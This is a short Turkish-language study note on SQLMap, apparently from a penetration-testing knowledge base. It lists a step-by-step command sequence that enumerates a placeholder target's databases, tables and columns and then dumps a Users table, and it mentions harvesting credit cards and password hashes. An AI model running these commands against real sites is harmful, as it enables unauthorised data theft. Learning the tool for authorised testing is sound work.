---
baslik: "SQLMap"
etiketler: [arac, sqlmap, sql-injection, sqli, veri-cekim, otomasyon]
kategori: varlik
olusturulma: 2026-04-08
guncelleme: 2026-04-08
kaynak_sayisi: 1
ilgili_kaynaklar: [195 Sqlmap.txt]
---

# SQLMap

**SQLMap**, web uygulamalarındaki [[sql-enjeksiyonu]] (SQLi) zafiyetlerini tespit etmeyi ve ardından tüm veritabanı (Database) şemasını şifreler dahil komple ele geçirip indirmeyi sağlayan en ünlü ve güçlü açık kaynaklı otomasyon programıdır.

Binlerce kombinasyonlu Tırnak atlatmaları, Time-Based veya Error-Based kör (Blind) denemeleri otomatik arka planda yaparak sızma testi uzmanın manuel kod yazmasına gerek bırakmaz.

## Temel Kullanım Örneği

Tek ihtiyacı enjeksiyon yapabileceği parametreli (Bozuk) bir URL'dir:
`sqlmap -u "http://hedefsite.com/info.php?id=1"`

Sistemi bulduğunda şu komut silsileleriyle hareket edilir:
1. Etrafta hangi veritabanı var? -> `sqlmap -u "..." --dbs` (Database İsimlerini çeker, Örn: `OWASP_10`)
2. Veritabanını öğrendik, Tabloları getir -> `sqlmap -u "..." -D OWASP_10 --tables`
3. Tabloyu da (Ovasp10->Users) öğrendik, içindeki Sütun isimleri nedir? -> `sqlmap -u "..." -D OWASP_10 -T Users --columns`
4. Artık her şeyi biliyoruz, İndir! (Dump) -> `sqlmap -u "..." -D OWASP_10 -T Users --dump`

Bu işlemler sonucunda kredi kartları, hashlenmiş parolalar, özel şifreler saniyeler içerisinde terminal ekranına basılır. SQLMap web sunucusunun arka tarafta MySQL, PostgreSQL veya Oracle kullanıldığını kendisi izleyip tespit eder.
